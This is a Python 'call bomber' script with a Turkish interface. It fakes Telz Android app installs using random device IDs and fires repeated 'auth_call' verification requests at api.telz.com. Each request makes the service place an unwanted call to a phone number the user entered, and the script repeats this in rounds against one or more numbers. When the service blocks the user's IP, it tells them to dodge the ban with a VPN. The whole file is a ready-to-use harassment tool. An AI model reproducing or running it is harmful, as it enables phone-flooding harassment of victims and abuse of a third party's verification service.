import time
import random
import string
import uuid
import json
import requests
import os
from mechanize import Browser
from user_agent import generate_user_agent
os.system("clear")

E = '\033[1;31m'
G = '\033[1;35m'
Q = '\033[1;36m'
S = '\033[1;33m'

print("""
            \x1b[1;32m_  __      \x1b[1;31mCall Boomber Tool         \x1b[1;32m_
           \x1b[1;32m| |/ /   ___   _ __     ___  __   __ (_)  ____
           | ' /   / _ \ | '_ \   / _ \ \ \ / / | | |_  /
           | . \  |  __/ | | | | |  __/  \ V /  | |  / /
           |_|\_\  \___| |_| |_|  \___|   \_/   |_| /___|
 \x1b[1;32m══════════════════════════════════════════════════════════════════""")

class CihazBilgisi:
    @staticmethod
    def uret():
        zaman_damgasi = round(time.time() * 1000)
        cihaz_id = ''.join(random.choices(string.ascii_lowercase + string.digits, k=16))
        cihaz_uuid = str(uuid.uuid4())
        return zaman_damgasi, cihaz_id, cihaz_uuid

class ApiIstemi:
    def __init__(self, temel_basliklar):
        self.basliklar = temel_basliklar

    def gonder(self, adres, veri):
        try:
            yanit = requests.post(adres, data=veri, headers=self.basliklar)
            return (yanit.ok and "ok" in yanit.text, yanit.text)
        except Exception as e:
            return (False, str(e))

class UygulamaKurucu:
    def __init__(self, telefon_numarasi, basliklar):
        self.telefon_numarasi = telefon_numarasi
        self.api_istemci = ApiIstemi(basliklar)
        self.kurulum_api = "https://api.telz.com/app/install"
        self.dogrulama_api = "https://api.telz.com/app/auth_call"

    def kur(self, tekrar_sayisi=2):
        ts, android_id, uid = CihazBilgisi.uret()
        kurulum_verisi = json.dumps({
            "android_id": android_id,
            "app_version": "17.5.17",
            "event": "install",
            "google_exists": "yes",
            "os": "android",
            "os_version": "9",
            "play_market": True,
            "ts": ts,
            "uuid": uid
        })
        for _ in range(tekrar_sayisi):
            basarili, _ = self.api_istemci.gonder(self.kurulum_api, kurulum_verisi)
            if basarili:
                self.dogrula(ts, android_id, uid)

    def dogrula(self, ts, android_id, uid):
        dogrulama_verisi = json.dumps({
            "android_id": android_id,
            "app_version": "17.5.17",
            "attempt": "0",
            "event": "auth_call",
            "lang": "ar",
            "os": "android",
            "os_version": "9",
            "phone": f"+{self.telefon_numarasi}",
            "ts": ts,
            "uuid": uid
        })
        basarili, yanit = self.api_istemci.gonder(self.dogrulama_api, dogrulama_verisi)
        if basarili:
            print(f"\x1b[1;32m\n✅ +{self.telefon_numarasi} Numarasına Başarılı Arama Gönderildi .")
        else:
            print(f"\x1b[1;31m\n❌ +{self.telefon_numarasi} Numarasına Arama Gönderilmedi : {yanit}")

def numaralari_isle(numaralar, tekrar):
    basliklar = {
        "User-Agent": "Telz-Android/17.5.17",
        "Content-Type": "application/json"
    }

    try:
        for tur in range(1, tekrar + 1):
            print(f"\n\x1b[1;36m🔁 {tur}. Tur Başlıyor ({tekrar} turdan)")
            for numara in numaralar:
                kurucu = UygulamaKurucu(numara, basliklar)
                kurucu.kur(tekrar_sayisi=1)
            if tur < tekrar:
                print(f"\x1b[1;33m⏳ 60 Saniye Sonra Sonraki Tur...")
                time.sleep(60)
    except Exception as e:
        print("\x1b[1;31mIP Ban Yedin Vpn Açıp Tekrar Dene ⛔")

if __name__ == "__main__":

    print("\x1b[1;33m📝 Nasıl Kullanır : Çoklu Gönderim İçin Numaraların Arasına Virgül Koyarak Atın Tekli Gönderim İçin 1 Tane Numara Yazıp Enterle.\n\n\x1b[1;33m📌Örnek :
👤Tekli Gönderim : +905466781432
👥Çoklu Gönderim : +905466781432,+90541112233")

    yazi = input("\n\x1b[1;35m📞 Numara Gir : ")
    try:
        tekrar = int(input("\x1b[1;35m🔁 Kaç Kez Arama Gönderilsin : "))
    except ValueError:
        tekrar = 0

    numaralar = [num.strip().replace("+", "") for num in yazi.split(",") if num.strip().replace("+", "").isdigit()]

    if not numaralar or tekrar < 1:
        print("\x1b[1;31m❗Eksik Veya Yanlış Tuşladın")
    else:
        print(f"\x1b[1;32m\n📞 Arama Gönderiliyor, {tekrar} Tur Boyunca Bomber Yapılacak...")
        numaralari_isle(numaralar, tekrar)
        print("\n\x1b[1;32m🎯 Bomber Tamamlandı, İyi Eğlenceler! Ctrl + C ile çıkabilirsin.")

